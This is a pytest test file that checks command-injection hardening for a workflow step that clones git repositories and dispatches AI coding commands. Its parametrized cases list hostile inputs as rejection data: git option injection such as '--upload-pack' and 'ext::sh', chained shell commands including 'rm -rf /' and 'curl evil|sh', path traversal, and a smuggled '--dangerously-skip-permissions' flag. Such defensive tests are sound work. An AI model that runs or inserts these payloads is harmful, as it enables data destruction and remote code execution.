"""CWE-78 hardening: external data is validated before reaching subprocess."""

from __future__ import annotations

import shutil
import subprocess
from pathlib import Path

import pytest

from conftest import FakeIntegration, load_step_package, make_feature, make_member, write_workspace


@pytest.fixture()
def validation():
    return load_step_package().validation


@pytest.fixture()
def bootstrap_module():
    return load_step_package().bootstrap


@pytest.fixture()
def no_subprocess(monkeypatch):
    """Record (and refuse) every subprocess.run / Popen call."""
    calls: list = []

    def refuse(*args, **kwargs):
        calls.append(args[0] if args else kwargs.get("args"))
        raise AssertionError(f"subprocess reached with {calls[-1]!r}")

    monkeypatch.setattr(subprocess, "run", refuse)
    monkeypatch.setattr(subprocess, "Popen", refuse)
    return calls


# -- validators ---------------------------------------------------------------


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/acme/repo.git",
        "http://git.internal/acme/repo.git",
        "ssh://git@github.com/acme/repo.git",
        "file:///srv/git/repo.git",
        "git@github.com:acme/repo.git",
        "git.example.com:team/web.git",
        "host:path",
        "scheme-looking:path",
        "config-alias:acme/repo.git",
        "git@example.org:/srv/git/team:repo.git",
        "host:dir:with:colons",
        "host:/srv/git/team:repo.git",
        "/srv/git/repo",
        "../remotes/repo",
        "remotes/my repo",
    ],
)
def test_git_url_accepts_allowed_forms(validation, url):
    assert validation.validate_git_url(url) == url


@pytest.mark.parametrize(
    "url",
    [
        "--upload-pack=touch /tmp/pwned",
        "-u touch /tmp/pwned",
        "ext::sh -c touch% /tmp/pwned",
        "fd::17",
        "git@host::cmd",
        "git://github.com/acme/repo.git",
        "ftp://example.com/repo.git",
        "https://github.com/acme/repo.git\n--upload-pack=x",
        "https://github.com/acme/repo .git",
        "https://",
        "",
        None,
        42,
    ],
)
def test_git_url_rejects_injection_and_unknown_schemes(validation, url):
    with pytest.raises(validation.UnsafeArgumentError):
        validation.validate_git_url(url)


def test_path_within_rejects_traversal(validation, tmp_path):
    boundary = tmp_path / "workspace"
    boundary.mkdir()
    assert validation.validate_path_within(boundary / "repo", boundary, name="p") == boundary / "repo"
    assert validation.validate_path_within(boundary / "a" / ".." / "b", boundary, name="p") == boundary / "b"
    for bad in (boundary / ".." / "evil", boundary, Path("/etc/passwd"), "-rf"):
        with pytest.raises(validation.UnsafeArgumentError):
            validation.validate_path_within(bad, boundary, name="p")


def test_path_within_rejects_symlink_escape(validation, tmp_path):
    boundary = tmp_path / "workspace"
    boundary.mkdir()
    (boundary / "link").symlink_to(tmp_path)
    with pytest.raises(validation.UnsafeArgumentError):
        validation.validate_path_within(boundary / "link" / "evil", boundary, name="p")


@pytest.mark.parametrize("value", ["-q", "--exclude-standard", "../x", "a/../../x", "/abs", "a\x00b"])
def test_relative_arg_rejects(validation, value):
    with pytest.raises(validation.UnsafeArgumentError):
        validation.validate_relative_arg(value, name="rel")


def test_relative_arg_accepts(validation):
    assert validation.validate_relative_arg("apps/web", name="rel") == "apps/web"


@pytest.mark.parametrize(
    "command",
    [
        "speckit.multirepo.implement; rm -rf /",
        "speckit.implement && curl evil|sh",
        "$(touch /tmp/pwned)",
        "`id`",
        "bin/claude",
        "/usr/bin/claude",
        "..\\claude",
        "speckit.implement --dangerously-skip-permissions",
        "-p",
        "",
        "a\nb",
        None,
    ],
)
def test_command_name_rejects_metacharacters_paths_and_args(validation, command):
    with pytest.raises(validation.UnsafeArgumentError):
        validation.validate_command_name(command)


def test_command_and_model_names_accept_plain_identifiers(validation):
    assert validation.validate_command_name("speckit.multirepo.implement") == "speckit.multirepo.implement"
    for model in ("claude-sonnet-4-5", "openai/gpt-4o", "llama3:8b"):
        assert validation.validate_model_name(model) == model
    for model in ("--model x", "gpt; id", "-x", "a b"):
        with pytest.raises(validation.UnsafeArgumentError):
            validation.validate_model_name(model)


def test_shell_argv_validation(validation):
    sh = shutil.which("sh")
    assert validation.validate_shell_argv([sh, "-c", "true"]) == [sh, "-c", "true"]
    bash = shutil.which("bash")
    for bad in (
        [],
        "sh -c true",
        ["sh", "-c", "true"],  # not absolute
        [bash, "-c", "true"] if bash else ["/bin/bash", "-c", "true"],  # not allowed
        [sh, "-x", "true"],
        [sh, "-c", "-x"],
        [sh, "-c", "   "],
        [sh, "-c", "true\x00rm"],
        [sh, "-c", "true", "extra"],
    ):
        with pytest.raises(validation.UnsafeArgumentError):
            validation.validate_shell_argv(bad)


# -- bootstrap ----------------------------------------------------------------


@pytest.mark.parametrize(
    "member",
    [
        {"id": "evil", "path": "../repo-evil", "url": "--upload-pack=touch /tmp/pwned"},
        {"id": "evil", "path": "../repo-evil", "url": "ext::sh -c touch% /tmp/pwned"},
        {"id": "evil", "path": "../../escaped", "url": "https://github.com/acme/repo.git"},
        {"id": "evil", "path": "/tmp/escaped-abs", "url": "https://github.com/acme/repo.git"},
    ],
)
def test_bootstrap_rejects_malicious_member_before_git(
    tmp_path, workspace_module, bootstrap_module, no_subprocess, member
):
    central = tmp_path / "ws" / "central"
    central.mkdir(parents=True)
    write_workspace(central, members=[member])

    with pytest.raises(bootstrap_module.BootstrapError) as excinfo:
        bootstrap_module.bootstrap_workspace(workspace_module.load_workspace(central))

    assert "refusing to clone" in str(excinfo.value)
    assert excinfo.value.result["failed"] == ["evil"]
    assert no_subprocess == []
    assert not (tmp_path / "escaped").exists()


def test_is_ignored_never_passes_unsafe_rel_to_git(tmp_path, bootstrap_module, no_subprocess):
    assert bootstrap_module._is_ignored(tmp_path, "-q", "/-q/\n") is True
    assert bootstrap_module._is_ignored(tmp_path, "../outside", "") is False
    assert no_subprocess == []


def test_bootstrap_dry_run_reports_refused_members(
    tmp_path, workspace_module, bootstrap_module, no_subprocess
):
    central = tmp_path / "ws" / "central"
    central.mkdir(parents=True)
    write_workspace(
        central,
        members=[
            {"id": "ok", "path": "../repo-ok", "url": "https://github.com/acme/repo.git"},
            {"id": "evil", "path": "../repo-evil", "url": "ext::sh -c touch% /tmp/pwned"},
        ],
    )

    result = bootstrap_module.bootstrap_workspace(
        workspace_module.load_workspace(central), dry_run=True
    )

    members = {m["repo"]: m for m in result["members"]}
    assert members["ok"]["status"] == "would-clone"
    assert members["evil"]["status"] == "failed"
    assert "refusing to clone" in members["evil"]["reason"]
    assert result["failed"] == ["evil"]
    assert no_subprocess == []


# -- step command / model -----------------------------------------------------


def test_step_validate_rejects_unsafe_command_and_model():
    step_module = load_step_package()
    errors = step_module.MultiRepoImplementStep().validate(
        {"id": "i", "type": "multirepo-implement", "command": "speckit.implement; rm -rf /", "model": "x --y"}
    )
    assert any("command must be a bare command name" in e for e in errors)
    assert any("model must match" in e for e in errors)
    assert step_module.MultiRepoImplementStep().validate(
        {"id": "i", "type": "multirepo-implement", "command": "{{ inputs.command }}"}
    ) == []


@pytest.mark.parametrize(
    ("config", "inputs"),
    [
        ({"command": "$(touch pwned)"}, {}),
        ({"command": "{{ inputs.command }}"}, {"command": "speckit.implement && id"}),
        ({"model": "{{ inputs.model }}"}, {"model": "gpt --dangerously-skip-permissions"}),
    ],
)
def test_step_execute_rejects_unsafe_command_before_dispatch(tmp_path, monkeypatch, config, inputs):
    step_module = load_step_package()
    central = write_workspace(tmp_path, members=[{"id": "s3", "path": "repo-s3"}])
    make_member(tmp_path, "s3")
    feature = make_feature(central, task_files={"s3": "- [ ] T001 implement\n"})
    calls: list = []
    import specify_cli.integrations as integrations_module

    monkeypatch.setattr(integrations_module, "get_integration", lambda key: FakeIntegration(calls))

    result = step_module.MultiRepoImplementStep().execute(
        {"id": "i", "type": "multirepo-implement", "feature": str(feature), **config},
        step_module.StepContext(project_root=str(central), inputs=inputs),
    )

    assert result.status == step_module.StepStatus.FAILED
    assert calls == []


def test_run_dispatch_revalidates_command(tmp_path):
    step_module = load_step_package()
    calls: list = []
    member = step_module.Member(id="s3", path=tmp_path, tasks_file="tasks/s3.md")
    result: dict = {"wave": 0, "attempts": 1, "integration": "fake"}
    ok = step_module.MultiRepoImplementStep._run_dispatch(
        FakeIntegration(calls),
        {
            "command": "x|sh", "model": None, "max_concurrency": 2, "dispatch_timeout": 5,
            "on_permission_denied": "fail", "idle_warning": 300,
        },
        member,
        "tasks/s3.md",
        result,
        tmp_path / "s3.dispatch.log",
        tmp_path / "tasks" / "s3.md",
        lambda *_args, **_fields: None,
    )
    assert ok is False
    assert "UnsafeArgumentError" in result["error"]
    assert calls == []


# -- verification -------------------------------------------------------------


def test_run_bounded_rejects_unvalidated_argv(tmp_path, no_subprocess):
    verification = load_step_package().verification
    for argv in (["rm", "-rf", "/"], [shutil.which("sh"), "-c", "-i"], []):
        exit_code, output, timed_out = verification._run_bounded(argv, cwd=tmp_path, timeout=5)
        assert exit_code is None and not timed_out
        assert output.startswith("rejected command:")
    assert no_subprocess == []
